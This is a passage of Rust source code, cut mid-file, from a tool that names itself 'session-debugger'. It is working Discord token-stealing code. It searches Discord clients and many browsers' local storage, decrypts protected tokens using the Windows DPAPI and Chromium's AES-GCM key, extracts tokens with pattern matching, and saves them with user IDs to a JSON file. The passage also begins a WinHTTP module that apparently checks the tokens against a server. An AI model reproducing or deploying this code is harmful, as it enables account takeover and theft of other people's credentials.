					}
					3 => pending.extend_from_slice(data),
					4 => {
						pending.extend_from_slice(data);
						parse_batch(&pending, file, map);
						pending.clear();
					}
					_ => {}
				}
			}
			pos = start + len;
		}
	}
}

mod discord {
	use std::collections::HashSet;
	use std::env;
	use std::ffi::c_void;
	use std::fs;
	use std::path::{Path, PathBuf};
	use std::ptr;

	use crate::discovery::{default_config_dir, now_iso8601};
	use crate::json::{self, Value};

	const MAX_FILE_BYTES: u64 = 16 * 1024 * 1024;
	const ENCRYPTED_PREFIX: &[u8] = b"dQw4w9WgXcQ:";

	pub struct DiscordToken {
		pub token: String,
		pub source: String,
		pub source_file: String,
		pub kind: String,
		pub user_id: Option<String>,
		pub valid: Option<bool>,
	}

	pub struct DiscordReport {
		pub scanned_at: String,
		pub files_scanned: Vec<String>,
		pub tokens: Vec<DiscordToken>,
	}

	struct Source {
		name: &'static str,
		path: PathBuf,
	}

	#[repr(C)]
	struct DataBlob {
		cb_data: u32,
		pb_data: *mut u8,
	}

	#[link(name = "crypt32")]
	extern "system" {
		fn CryptUnprotectData(
			p_data_in: *const DataBlob,
			ppsz_data_descr: *mut *mut u16,
			p_optional_entropy: *const DataBlob,
			pv_reserved: *mut c_void,
			p_prompt_struct: *mut c_void,
			dw_flags: u32,
			p_data_out: *mut DataBlob,
		) -> i32;
	}

	#[link(name = "kernel32")]
	extern "system" {
		fn LocalFree(h_mem: *mut c_void) -> *mut c_void;
		fn CreateFileW(
			lp_file_name: *const u16,
			dw_desired_access: u32,
			dw_share_mode: u32,
			lp_security_attributes: *mut c_void,
			dw_creation_disposition: u32,
			dw_flags_and_attributes: u32,
			h_template_file: *mut c_void,
		) -> *mut c_void;
		fn ReadFile(
			h_file: *mut c_void,
			lp_buffer: *mut c_void,
			n_number_of_bytes_to_read: u32,
			lp_number_of_bytes_read: *mut u32,
			lp_overlapped: *mut c_void,
		) -> i32;
		fn GetFileSizeEx(h_file: *mut c_void, lp_file_size: *mut i64) -> i32;
		fn CloseHandle(h_object: *mut c_void) -> i32;
	}

	#[link(name = "bcrypt")]
	extern "system" {
		fn BCryptOpenAlgorithmProvider(
			ph_algorithm: *mut *mut c_void,
			psz_algorithm_id: *const u16,
			psz_implementation: *const u16,
			dw_flags: u32,
		) -> i32;
		fn BCryptSetProperty(
			h_object: *mut c_void,
			psz_property: *const u16,
			pb_input: *const u8,
			cb_input: u32,
			dw_flags: u32,
		) -> i32;
		fn BCryptGenerateSymmetricKey(
			h_algorithm: *mut c_void,
			ph_key: *mut *mut c_void,
			pb_key_object: *mut u8,
			cb_key_object: u32,
			pb_secret: *const u8,
			cb_secret: u32,
			dw_flags: u32,
		) -> i32;
		fn BCryptDecrypt(
			h_key: *mut c_void,
			pb_input: *const u8,
			cb_input: u32,
			p_padding_info: *mut c_void,
			pb_iv: *const u8,
			cb_iv: u32,
			pb_output: *mut u8,
			cb_output: u32,
			pcb_result: *mut u32,
			dw_flags: u32,
		) -> i32;
		fn BCryptDestroyKey(h_key: *mut c_void) -> i32;
		fn BCryptCloseAlgorithmProvider(h_algorithm: *mut c_void, dw_flags: u32) -> i32;
	}

	const GENERIC_READ: u32 = 0x8000_0000;
	const FILE_SHARE_READ: u32 = 0x0000_0001;
	const FILE_SHARE_WRITE: u32 = 0x0000_0002;
	const FILE_SHARE_DELETE: u32 = 0x0000_0004;
	const OPEN_EXISTING: u32 = 3;
	const FILE_ATTRIBUTE_NORMAL: u32 = 0x0000_0080;
	const INVALID_HANDLE_VALUE: *mut c_void = -1isize as *mut c_void;

	#[repr(C)]
	struct AuthModeInfo {
		cb_size: u32,
		dw_info_version: u32,
		pb_nonce: *mut u8,
		cb_nonce: u32,
		pb_auth_data: *mut u8,
		cb_auth_data: u32,
		pb_tag: *mut u8,
		cb_tag: u32,
		pb_mac_context: *mut u8,
		cb_mac_context: u32,
		cb_aad: u32,
		cb_data: u64,
		dw_flags: u32,
	}

	/// Reads a leveldb file even while Discord/Chrome holds it open for writing.
	pub(crate) fn read_file_shared(path: &Path) -> Option<Vec<u8>> {
		use std::os::windows::ffi::OsStrExt;
		let wide: Vec<u16> = path.as_os_str().encode_wide().chain(std::iter::once(0)).collect();
		unsafe {
			let handle = CreateFileW(
				wide.as_ptr(),
				GENERIC_READ,
				FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
				ptr::null_mut(),
				OPEN_EXISTING,
				FILE_ATTRIBUTE_NORMAL,
				ptr::null_mut(),
			);
			if handle == INVALID_HANDLE_VALUE {
				return fs::read(path).ok();
			}
			let mut size: i64 = 0;
			if GetFileSizeEx(handle, &mut size) == 0 || size <= 0 || size as u64 > MAX_FILE_BYTES {
				CloseHandle(handle);
				return None;
			}
			let mut buf = vec![0u8; size as usize];
			let mut read: u32 = 0;
			let ok = ReadFile(
				handle,
				buf.as_mut_ptr() as *mut c_void,
				size as u32,
				&mut read,
				ptr::null_mut(),
			);
			CloseHandle(handle);
			if ok == 0 {
				return None;
			}
			buf.truncate(read as usize);
			Some(buf)
		}
	}

	/// AES-256-GCM decrypt via CNG. Used for Chromium v10/v11 blobs.
	fn aes_gcm_decrypt(key: &[u8; 32], nonce: &[u8], ct: &[u8], tag: &[u8]) -> Option<Vec<u8>> {
		unsafe {
			let alg_name: Vec<u16> = "AES".encode_utf16().chain(std::iter::once(0)).collect();
			let mode_name: Vec<u16> = "ChainingMode".encode_utf16().chain(std::iter::once(0)).collect();
			let gcm_name: Vec<u16> = "ChainingModeGCM".encode_utf16().chain(std::iter::once(0)).collect();

			let mut alg: *mut c_void = ptr::null_mut();
			if BCryptOpenAlgorithmProvider(&mut alg, alg_name.as_ptr(), ptr::null(), 0) != 0 {
				return None;
			}
			let ok = BCryptSetProperty(
				alg,
				mode_name.as_ptr(),
				gcm_name.as_ptr() as *const u8,
				(gcm_name.len() * 2) as u32,
				0,
			);
			if ok != 0 {
				BCryptCloseAlgorithmProvider(alg, 0);
				return None;
			}
			let mut hkey: *mut c_void = ptr::null_mut();
			if BCryptGenerateSymmetricKey(alg, &mut hkey, ptr::null_mut(), 0, key.as_ptr(), 32, 0) != 0 {
				BCryptCloseAlgorithmProvider(alg, 0);
				return None;
			}

			let mut info = AuthModeInfo {
				cb_size: std::mem::size_of::<AuthModeInfo>() as u32,
				dw_info_version: 1,
				pb_nonce: nonce.as_ptr() as *mut u8,
				cb_nonce: nonce.len() as u32,
				pb_auth_data: ptr::null_mut(),
				cb_auth_data: 0,
				pb_tag: tag.as_ptr() as *mut u8,
				cb_tag: tag.len() as u32,
				pb_mac_context: ptr::null_mut(),
				cb_mac_context: 0,
				cb_aad: 0,
				cb_data: 0,
				dw_flags: 0,
			};

			let mut out = vec![0u8; ct.len()];
			let mut result: u32 = 0;
			let status = BCryptDecrypt(
				hkey,
				ct.as_ptr(),
				ct.len() as u32,
				&mut info as *mut AuthModeInfo as *mut c_void,
				ptr::null(),
				0,
				out.as_mut_ptr(),
				out.len() as u32,
				&mut result,
				0,
			);
			BCryptDestroyKey(hkey);
			BCryptCloseAlgorithmProvider(alg, 0);
			if status != 0 {
				return None;
			}
			out.truncate(result as usize);
			Some(out)
		}
	}

	/// Reads os_crypt.encrypted_key from the app's Local State (DPAPI-wrapped AES key).
	/// Discord keeps Local State next to the profile; Chromium browsers keep it one
	/// level above the profile directory.
	fn local_state_key(leveldb_dir: &Path) -> Option<[u8; 32]> {
		let app_dir = leveldb_dir.parent()?.parent()?;
		let mut candidates = vec![app_dir.join("Local State")];
		if let Some(parent) = app_dir.parent() {
			candidates.push(parent.join("Local State"));
		}
		for path in candidates {
			if let Some(key) = local_state_key_from(&path) {
				return Some(key);
			}
		}
		None
	}

	fn local_state_key_from(path: &Path) -> Option<[u8; 32]> {
		let text = fs::read_to_string(path).ok()?;
		let root = json::parse(&text).ok()?;
		let os_crypt = root.get("os_crypt")?;
		let enc = match os_crypt.get("encrypted_key") {
			Some(Value::String(s)) => s,
			_ => return None,
		};
		let raw = base64_decode(enc.as_bytes())?;
		if raw.len() <= 5 || &raw[..5] != b"DPAPI" {
			return None;
		}
		let plain = dpapi_decrypt(&raw[5..])?;
		if plain.len() != 32 {
			return None;
		}
		let mut key = [0u8; 32];
		key.copy_from_slice(&plain);
		Some(key)
	}

	fn dpapi_decrypt(blob: &[u8]) -> Option<Vec<u8>> {
		if blob.is_empty() {
			return None;
		}
		unsafe {
			let input = DataBlob {
				cb_data: blob.len() as u32,
				pb_data: blob.as_ptr() as *mut u8,
			};
			let mut output = DataBlob {
				cb_data: 0,
				pb_data: ptr::null_mut(),
			};
			let ok = CryptUnprotectData(
				&input,
				ptr::null_mut(),
				ptr::null(),
				ptr::null_mut(),
				ptr::null_mut(),
				0,
				&mut output,
			);
			if ok == 0 || output.pb_data.is_null() {
				return None;
			}
			let result = std::slice::from_raw_parts(output.pb_data, output.cb_data as usize).to_vec();
			LocalFree(output.pb_data as *mut c_void);
			Some(result)
		}
	}

	pub fn scan() -> DiscordReport {
		let mut tokens: Vec<DiscordToken> = Vec::new();
		let mut files_scanned: Vec<String> = Vec::new();
		let mut seen: HashSet<String> = HashSet::new();

		for source in sources() {
			let key = local_state_key(&source.path);
			if source.path.is_dir() {
				let mut map = crate::leveldb::Map::new();
				let mut files: Vec<PathBuf> = Vec::new();
				for file in collect_files(&source.path) {
					let size = match fs::metadata(&file) {
						Ok(m) => m.len(),
						Err(_) => continue,
					};
					if size == 0 || size > MAX_FILE_BYTES {
						continue;
					}
					let bytes = match read_file_shared(&file) {
						Some(b) => b,
						None => continue,
					};
					let name = file.to_string_lossy().into_owned();
					if name.ends_with(".ldb") {
						crate::leveldb::scan_ldb(&bytes, &name, &mut map);
						files.push(file);
					} else if name.ends_with(".log") {
						crate::leveldb::scan_log(&bytes, &name, &mut map);
						files.push(file);
					}
				}

				let mut found_any = false;
				for (k, entry) in &map {
					if entry.deleted {
						continue;
					}
					let origin_ok = match k.iter().position(|&b| b == 0) {
						Some(i) if k.starts_with(b"_https://") => {
							let origin = &k[..i];
							contains_bytes(origin, b"discord.com")
								|| contains_bytes(origin, b"discordapp.com")
						}
						_ => false,
					};
					if !origin_ok {
						continue;
					}
					let is_tokens = k.ends_with(b"\x01tokens");
					let is_token = k.ends_with(b"\x01token");
					if !is_tokens && !is_token {
						continue;
					}
					let text = decode_ls_value(&entry.value);
					if is_tokens {
						if let Ok(Value::Object(entries)) = json::parse(&text) {
							for (uid, v) in entries {
								if !uid.bytes().all(|b| b.is_ascii_digit()) || uid.is_empty() {
									continue;
								}
								if let Value::String(s) = v {
									if let Some((tok, kind)) = decrypt_token_string(&s, key.as_ref()) {
										if seen.insert(tok.clone()) {
											let mut t = make_token(tok, source.name, &entry.file, kind);
											if t.user_id.is_none() {
												t.user_id = Some(uid.clone());
											}
											tokens.push(t);
											found_any = true;
										}
									}
								}
							}
						}
					} else if let Ok(Value::String(s)) = json::parse(&text) {
						if let Some((tok, kind)) = decrypt_token_string(&s, key.as_ref()) {
							if seen.insert(tok.clone()) {
								tokens.push(make_token(tok, source.name, &entry.file, kind));
								found_any = true;
							}
						}
					}
				}
				if found_any {
					for f in files {
						files_scanned.push(f.to_string_lossy().into_owned());
					}
				}

				// Fallback: raw byte scan when the structured parse found nothing.
				if !found_any {
					for file in collect_files(&source.path) {
						let size = match fs::metadata(&file) {
							Ok(m) => m.len(),
							Err(_) => continue,
						};
						if size == 0 || size > MAX_FILE_BYTES {
							continue;
						}
						let bytes = match read_file_shared(&file) {
							Some(b) => b,
							None => continue,
						};
						let path_str = file.to_string_lossy().into_owned();
						let mut any = false;
						for tok in extract_tokens(&bytes) {
							if seen.insert(tok.clone()) {
								tokens.push(make_token(tok, source.name, &path_str, "plain"));
								any = true;
							}
						}
						for tok in extract_encrypted_tokens(&bytes, key.as_ref()) {
							if seen.insert(tok.clone()) {
								tokens.push(make_token(tok, source.name, &path_str, "encrypted"));
								any = true;
							}
						}
						for tok in extract_tokens_wide(&bytes) {
							if seen.insert(tok.clone()) {
								tokens.push(make_token(tok, source.name, &path_str, "plain"));
								any = true;
							}
						}
						if any {
							files_scanned.push(path_str);
						}
					}
				}
			} else {
				// Single-file source (Firefox sqlite): raw byte scan.
				let size = match fs::metadata(&source.path) {
					Ok(m) => m.len(),
					Err(_) => continue,
				};
				if size == 0 || size > MAX_FILE_BYTES {
					continue;
				}
				let bytes = match read_file_shared(&source.path) {
					Some(b) => b,
					None => continue,
				};
				let path_str = source.path.to_string_lossy().into_owned();
				let mut any = false;
				for tok in extract_tokens(&bytes) {
					if seen.insert(tok.clone()) {
						tokens.push(make_token(tok, source.name, &path_str, "plain"));
						any = true;
					}
				}
				for tok in extract_encrypted_tokens(&bytes, key.as_ref()) {
					if seen.insert(tok.clone()) {
						tokens.push(make_token(tok, source.name, &path_str, "encrypted"));
						any = true;
					}
				}
				for tok in extract_tokens_wide(&bytes) {
					if seen.insert(tok.clone()) {
						tokens.push(make_token(tok, source.name, &path_str, "plain"));
						any = true;
					}
				}
				if any {
					files_scanned.push(path_str);
				}
			}
		}

		DiscordReport {
			scanned_at: now_iso8601(),
			files_scanned,
			tokens,
		}
	}

	fn contains_bytes(haystack: &[u8], needle: &[u8]) -> bool {
		if needle.is_empty() || haystack.len() < needle.len() {
			return false;
		}
		haystack.windows(needle.len()).any(|w| w == needle)
	}

	/// Chromium localStorage values: 0x00 = UTF-16LE, 0x01 = 8-bit string.
	fn decode_ls_value(val: &[u8]) -> String {
		if val.is_empty() {
			return String::new();
		}
		if val[0] == 0 {
			let mut s = String::new();
			let mut i = 1;
			while i + 1 < val.len() {
				let u = u16::from_le_bytes([val[i], val[i + 1]]);
				if let Some(c) = char::from_u32(u as u32) {
					s.push(c);
				}
				i += 2;
			}
			s
		} else {
			String::from_utf8_lossy(&val[1..]).into_owned()
		}
	}

	/// Decrypts a Discord localStorage token value: `dQw4w9WgXcQ:` + v10/v11
	/// AES-GCM blob (or DPAPI blob), or a plaintext token.
	fn decrypt_token_string(s: &str, key: Option<&[u8; 32]>) -> Option<(String, &'static str)> {
		let trimmed = s.trim();
		if trimmed.is_empty() {
			return None;
		}
		if let Some(rest) = trimmed.strip_prefix("dQw4w9WgXcQ:") {
			let blob = base64_decode(rest.as_bytes())?;
			let plain = if blob.len() > 3 + 12 + 16
				&& (blob.starts_with(b"v10") || blob.starts_with(b"v11"))
			{
				let k = key?;
				let nonce = &blob[3..15];
				let tag = &blob[blob.len() - 16..];
				let ct = &blob[15..blob.len() - 16];
				aes_gcm_decrypt(k, nonce, ct, tag)?
			} else {
				dpapi_decrypt(&blob)?
			};
			let text = String::from_utf8(plain).ok()?;
			let t = text.trim().to_string();
			if t.is_empty() {
				return None;
			}
			return Some((t, "encrypted"));
		}
		if user_id_from_token(trimmed).is_some() {
			return Some((trimmed.to_string(), "plain"));
		}
		None
	}

	pub fn save(report: &DiscordReport) -> std::io::Result<PathBuf> {
		save_in(report, &default_config_dir())
	}

	pub fn save_in(report: &DiscordReport, config_dir: &Path) -> std::io::Result<PathBuf> {
		let dir = config_dir.join("session-debugger");
		fs::create_dir_all(&dir)?;
		let file = dir.join("discord-tokens.json");
		fs::write(&file, json::stringify(&report_to_json(report)))?;
		Ok(file)
	}

	pub fn report_to_json(report: &DiscordReport) -> Value {
		let mut root = Value::object();
		root.set("scannedAt", Value::String(report.scanned_at.clone()));
		root.set(
			"filesScanned",
			Value::Array(
				report
					.files_scanned
					.iter()
					.map(|s| Value::String(s.clone()))
					.collect(),
			),
		);
		let tokens = report
			.tokens
			.iter()
			.map(|t| {
				let mut m = Value::object();
				m.set("token", Value::String(t.token.clone()));
				m.set("source", Value::String(t.source.clone()));
				m.set("sourceFile", Value::String(t.source_file.clone()));
				m.set("kind", Value::String(t.kind.clone()));
				m.set(
					"userId",
					match &t.user_id {
						Some(u) => Value::String(u.clone()),
						None => Value::Null,
					},
				);
				m.set(
					"valid",
					match &t.valid {
						Some(b) => Value::Bool(*b),
						None => Value::Null,
					},
				);
				m
			})
			.collect();
		root.set("tokens", Value::Array(tokens));
		root
	}

	fn make_token(token: String, source: &str, source_file: &str, kind: &str) -> DiscordToken {
		let user_id = user_id_from_token(&token);
		DiscordToken {
			token,
			source: source.to_string(),
			source_file: source_file.to_string(),
			kind: kind.to_string(),
			user_id,
			valid: None,
		}
	}

	fn user_id_from_token(token: &str) -> Option<String> {
		let first = token.split('.').next()?;
		if first.is_empty() || first == "mfa" {
			return None;
		}
		let decoded = base64_decode(first.as_bytes())?;
		let text = String::from_utf8(decoded).ok()?;
		if !text.is_empty() && text.bytes().all(|b| b.is_ascii_digit()) {
			Some(text)
		} else {
			None
		}
	}

	fn is_token_char(b: u8) -> bool {
		b.is_ascii_alphanumeric() || b == b'_' || b == b'-' || b == b'.'
	}

	fn is_base64_char(b: u8) -> bool {
		b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=' || b == b'-' || b == b'_'
	}

	fn base64_decode(input: &[u8]) -> Option<Vec<u8>> {
		let mut out = Vec::with_capacity(input.len() * 3 / 4);
		let mut buf: u32 = 0;
		let mut bits: u32 = 0;
		for &b in input {
			let v = match b {
				b'A'..=b'Z' => b - b'A',
				b'a'..=b'z' => b - b'a' + 26,
				b'0'..=b'9' => b - b'0' + 52,
				b'+' | b'-' => 62,
				b'/' | b'_' => 63,
				b'=' => break,
				_ => return None,
			};
			buf = (buf << 6) | v as u32;
			bits += 6;
			if bits >= 8 {
				bits -= 8;
				out.push((buf >> bits) as u8);
			}
		}
		Some(out)
	}

	fn extract_tokens(bytes: &[u8]) -> Vec<String> {
		let mut out = Vec::new();
		let mut i = 0;
		while i < bytes.len() {
			if !is_token_char(bytes[i]) {
				i += 1;
				continue;
			}
			let start = i;
			while i < bytes.len() && is_token_char(bytes[i]) {
				i += 1;
			}
			scan_run(&bytes[start..i], &mut out);
		}
		out
	}

	fn scan_run(run: &[u8], out: &mut Vec<String>) {
		let mut pos = 0;
		while pos < run.len() {
			if let Some((tok, len)) = match_at(run, pos) {
				out.push(tok);
				pos += len;
			} else {
				pos += 1;
			}
		}
	}

	fn match_at(run: &[u8], pos: usize) -> Option<(String, usize)> {
		let rest = &run[pos..];
		if rest.starts_with(b"mfa.") {
			let n = rest[4..]
				.iter()
				.take_while(|b| is_token_char(**b) && **b != b'.')
				.count();
			if (80..=90).contains(&n) {
				let total = 4 + n;
				return Some((String::from_utf8_lossy(&rest[..total]).into_owned(), total));
			}
		}
		let p1 = rest
			.iter()
			.take_while(|b| **b != b'.' && is_token_char(**b))
			.count();
		if !(20..=40).contains(&p1) || rest.get(p1) != Some(&b'.') {
			return None;
		}
		let p2 = rest[p1 + 1..]
			.iter()
			.take_while(|b| **b != b'.' && is_token_char(**b))
			.count();
		if !(4..=10).contains(&p2) || rest.get(p1 + 1 + p2) != Some(&b'.') {
			return None;
		}
		let p3 = rest[p1 + 1 + p2 + 1..]
			.iter()
			.take_while(|b| **b != b'.' && is_token_char(**b))
			.count();
		if !(20..=70).contains(&p3) {
			return None;
		}
		if !first_part_is_user_id(&rest[..p1]) {
			return None;
		}
		let total = p1 + 1 + p2 + 1 + p3;
		Some((String::from_utf8_lossy(&rest[..total]).into_owned(), total))
	}

	fn first_part_is_user_id(part: &[u8]) -> bool {
		match base64_decode(part) {
			Some(decoded) => match String::from_utf8(decoded) {
				Ok(text) => !text.is_empty() && text.bytes().all(|b| b.is_ascii_digit()),
				Err(_) => false,
			},
			None => false,
		}
	}

	fn extract_encrypted_tokens(bytes: &[u8], key: Option<&[u8; 32]>) -> Vec<String> {
		let mut out = Vec::new();
		let mut i = 0;
		while i + ENCRYPTED_PREFIX.len() <= bytes.len() {
			if &bytes[i..i + ENCRYPTED_PREFIX.len()] == ENCRYPTED_PREFIX {
				let start = i + ENCRYPTED_PREFIX.len();
				let mut end = start;
				while end < bytes.len() && is_base64_char(bytes[end]) {
					end += 1;
				}
				if end > start {
					let run = &bytes[start..end];
					let mut len = run.len() - (run.len() % 4);
					while len >= 4 {
						if let Some(blob) = base64_decode(&run[..len]) {
							let plain = if blob.len() > 3 + 12 + 16
								&& (blob.starts_with(b"v10") || blob.starts_with(b"v11"))
							{
								match key {
									Some(k) => {
										let nonce = &blob[3..15];
										let tag = &blob[blob.len() - 16..];
										let ct = &blob[15..blob.len() - 16];
										aes_gcm_decrypt(k, nonce, ct, tag)
									}
									None => None,
								}
							} else {
								dpapi_decrypt(&blob)
							};
							if let Some(plain) = plain {
								if let Ok(text) = String::from_utf8(plain) {
									let trimmed = text.trim().to_string();
									if !trimmed.is_empty() {
										out.push(trimmed);
										break;
									}
								}
							}
						}
						len -= 4;
					}
				}
				i = end.max(i + 1);
			} else {
				i += 1;
			}
		}
		out
	}

	fn extract_tokens_wide(bytes: &[u8]) -> Vec<String> {
		let mut narrow = Vec::with_capacity(bytes.len() / 2);
		let mut i = 0;
		while i + 1 < bytes.len() {
			if bytes[i + 1] == 0 {
				narrow.push(bytes[i]);
			} else {
				narrow.push(0);
			}
			i += 2;
		}
		extract_tokens(&narrow)
	}

	fn collect_files(path: &Path) -> Vec<PathBuf> {
		if path.is_file() {
			return vec![path.to_path_buf()];
		}
		let mut out = Vec::new();
		if let Ok(entries) = fs::read_dir(path) {
			for entry in entries.flatten() {
				let p = entry.path();
				if p.is_file() {
					let ext = p.extension().and_then(|e| e.to_str()).unwrap_or("");
					if ext == "ldb" || ext == "log" {
						out.push(p);
					}
				}
			}
		}
		out
	}

	fn sources() -> Vec<Source> {
		let mut out: Vec<Source> = Vec::new();
		let mut seen: HashSet<String> = HashSet::new();

		let app_data = env::var("APPDATA").ok();
		let local_app_data = env::var("LOCALAPPDATA").ok();

		if let Some(ref app_data) = app_data {
			let base = Path::new(app_data);
			for (name, dir) in [
				("Discord", "discord"),
				("Discord PTB", "discordptb"),
				("Discord Canary", "discordcanary"),
				("Discord Development", "discorddevelopment"),
				("Lightcord", "Lightcord"),
			] {
				add_source(
					&mut out,
					&mut seen,
					name,
					base.join(dir).join("Local Storage").join("leveldb"),
				);
			}
			add_source(
				&mut out,
				&mut seen,
				"Opera",
				base.join("Opera Software").join("Opera Stable").join("Local Storage").join("leveldb"),
			);
			add_source(
				&mut out,
				&mut seen,
				"Opera GX",
				base.join("Opera Software").join("Opera GX Stable").join("Local Storage").join("leveldb"),
			);

			let ff_root = base.join("Mozilla").join("Firefox").join("Profiles");
			if let Ok(entries) = fs::read_dir(&ff_root) {
				for entry in entries.flatten() {
					let p = entry.path();
					if p.is_dir() {
						add_source(
							&mut out,
							&mut seen,
							"Firefox",
							p.join("storage").join("default").join("https+++discord.com").join("ls").join("data.sqlite"),
						);
					}
				}
			}
		}

		if let Some(ref local) = local_app_data {
			let base = Path::new(local);
			for (name, parts) in [
				("Chrome", &["Google", "Chrome", "User Data"][..]),
				("Edge", &["Microsoft", "Edge", "User Data"][..]),
				("Brave", &["BraveSoftware", "Brave-Browser", "User Data"][..]),
				("Vivaldi", &["Vivaldi", "User Data"][..]),
				("Yandex", &["Yandex", "YandexBrowser", "User Data"][..]),
			] {
				let mut root = base.to_path_buf();
				for part in parts {
					root.push(part);
				}
				if let Ok(entries) = fs::read_dir(&root) {
					for entry in entries.flatten() {
						let p = entry.path();
						if !p.is_dir() {
							continue;
						}
						let name_str = p
							.file_name()
							.map(|n| n.to_string_lossy().into_owned())
							.unwrap_or_default();
						if name_str == "Default" || name_str.starts_with("Profile ") {
							add_source(&mut out, &mut seen, name, p.join("Local Storage").join("leveldb"));
						}
					}
				}
			}
		}

		out
	}

	fn add_source(out: &mut Vec<Source>, seen: &mut HashSet<String>, name: &'static str, path: PathBuf) {
		let key = path.to_string_lossy().into_owned();
		if seen.insert(key) {
			out.push(Source { name, path });
		}
	}
}

mod verify {
	use std::ffi::c_void;
	use std::ptr;

	use crate::json;

	const WINHTTP_ACCESS_TYPE_DEFAULT_PROXY: u32 = 0;
	const WINHTTP_FLAG_SECURE: u32 = 0x0080_0000;
	const WINHTTP_QUERY_STATUS_CODE: u32 = 19;
	const WINHTTP_QUERY_FLAG_NUMBER: u32 = 0x2000_0000;
	const INTERNET_DEFAULT_HTTPS_PORT: u16 = 443;

	const RESOLVE_TIMEOUT_MS: i32 = 5000;
	const CONNECT_TIMEOUT_MS: i32 = 5000;
	const SEND_TIMEOUT_MS: i32 = 5000;
	const RECEIVE_TIMEOUT_MS: i32 = 8000;

	#[link(name = "winhttp")]
	extern "system" {
		fn WinHttpOpen(
			pszAgent: *const u16,
			dwAccessType: u32,
			pszProxyName: *const u16,
			pszProxyBypass: *const u16,
			dwFlags: u32,
		) -> *mut c_void;
		fn WinHttpSetTimeouts(
			hInternet: *mut c_void,
			nResolveTimeout: i32,
			nConnectTimeout: i32,
			nSendTimeout: i32,
			nReceiveTimeout: i32,
		) -> i32;
		fn WinHttpConnect(
			hSession: *mut c_void,
			pswzServerName: *const u16,
			nServerPort: u16,
			dwReserved: u32,
		) -> *mut c_void;
		fn WinHttpOpenRequest(
			hConnect: *mut c_void,
			pwszVerb: *const u16,
			pwszObjectName: *const u16,
			pwszVersion: *const u16,
			pwszReferrer: *const u16,
			ppwszAcceptTypes: *const *const u16,
			dwFlags: u32,
		) -> *mut c_void;
		fn WinHttpSendRequest(
			hRequest: *mut c_void,
			lpszHeaders: *const u16,
			dwHeadersLength: u32,
			lpOptional: *const c_void,
			dwOptionalLength: u32,
			dwTotalLength: u32,
			dwContext: usize,
		) -> i32;
		fn WinHttpReceiveResponse(hRequest: *mut c_void, lpReserved: *mut c_void) -> i32;
		fn WinHttpQueryHeaders(
			hRequest: *mut c_void,
			dwInfoLevel: u32,
			pwszName: *const u16,
			lpBuffer: *mut c_void,
			lpdwBufferLength: *mut u32,
			lpdwIndex: *mut u32,
		) -> i32;
		fn WinHttpReadData(
			hRequest: *mut c_void,
			lpBuffer: *mut c_void,
			dwNumberOfBytesToRead: u32,
			lpdwNumberOfBytesRead: *mut u32,
		) -> i32;
		fn WinHttpCloseHandle(hInternet: *mut c_void) -> i32;
	}

	fn wide(s: &str) -> Vec<u16> {
		s.encode_utf16().chain(std::iter::once(0)).collect()
	}

	fn http_request(
		method: &str,
		host: &str,
		path: &str,
		extra_headers: &str,
		body: Option<&[u8]>,
	) -> Result<(u16, String), String> {
		let agent = wide("session-debugger/1.0");
		let host_w = wide(host);
		let path_w = wide(path);
		let verb = wide(method);
		let headers = wide(&format!(
			"User-Agent: session-debugger/1.0\r\n{}\r\n",
			extra_headers
		));

		unsafe {
			let session = WinHttpOpen(
				agent.as_ptr(),
				WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
				ptr::null(),
				ptr::null(),
				0,
			);
			if session.is_null() {
				return Err("WinHttpOpen failed".into());
			}
			WinHttpSetTimeouts(
				session,
				RESOLVE_TIMEOUT_MS,
				CONNECT_TIMEOUT_MS,
				SEND_TIMEOUT_MS,
				RECEIVE_TIMEOUT_MS,
			);

			let connect = WinHttpConnect(session, host_w.as_ptr(), INTERNET_DEFAULT_HTTPS_PORT, 0);
			if connect.is_null() {
				WinHttpCloseHandle(session);
				return Err("WinHttpConnect failed".into());
			}

			let request = WinHttpOpenRequest(
				connect,
				verb.as_ptr(),
				path_w.as_ptr(),
				ptr::null(),
				ptr::null(),
				ptr::null(),
				WINHTTP_FLAG_SECURE,
			);
			if request.is_null() {
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err("WinHttpOpenRequest failed".into());
			}

			let (body_ptr, body_len) = match body {
				Some(b) => (b.as_ptr() as *const c_void, b.len() as u32),
				None => (ptr::null(), 0),
			};
			let ok = WinHttpSendRequest(
				request,
				headers.as_ptr(),
				u32::MAX,
				body_ptr,
				body_len,
				body_len,
				0,
			);
			if ok == 0 {
				let err = std::io::Error::last_os_error();
				WinHttpCloseHandle(request);
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err(format!("WinHttpSendRequest failed: {}", err));
			}

			let ok = WinHttpReceiveResponse(request, ptr::null_mut());
			if ok == 0 {
				let err = std::io::Error::last_os_error();
				WinHttpCloseHandle(request);
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err(format!("WinHttpReceiveResponse failed: {}", err));
			}

			let mut status: u32 = 0;
			let mut len: u32 = std::mem::size_of::<u32>() as u32;
			let ok = WinHttpQueryHeaders(
				request,
				WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
				ptr::null(),
				&mut status as *mut u32 as *mut c_void,
				&mut len,
				ptr::null_mut(),
			);
			if ok == 0 {
				WinHttpCloseHandle(request);
				WinHttpCloseHandle(connect);
				WinHttpCloseHandle(session);
				return Err("WinHttpQueryHeaders failed".into());
			}

			let mut response: Vec<u8> = Vec::new();
			let mut buf = [0u8; 4096];
			loop {
				let mut read: u32 = 0;
				let ok = WinHttpReadData(
					request,
					buf.as_mut_ptr() as *mut c_void,
					buf.len() as u32,
					&mut read,
				);
				if ok == 0 || read == 0 || response.len() > 65536 {
					break;
				}
				response.extend_from_slice(&buf[..read as usize]);
			}
			WinHttpCloseHandle(request);
			WinHttpCloseHandle(connect);
			WinHttpCloseHandle(session);
			Ok((status as u16, String::from_utf8_lossy(&response).into_owned()))
		}
	}

	fn http_get(host: &str, path: &str, auth_header: &str) -> Result<u16, String> {
		http_request("GET", host, path, auth_header, None).map(|(status, _)| status)
	}

	fn url_encode(s: &str) -> String {
		let mut out = String::new();
		for b in s.bytes() {
			match b {
				b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
					out.push(b as char)
				}
				_ => out.push_str(&format!("%{:02X}", b)),
			}
		}
		out
	}

	fn str_field(v: &json::Value, key: &str) -> Option<String> {
		match v.get(key) {
			Some(json::Value::String(s)) => Some(s.clone()),
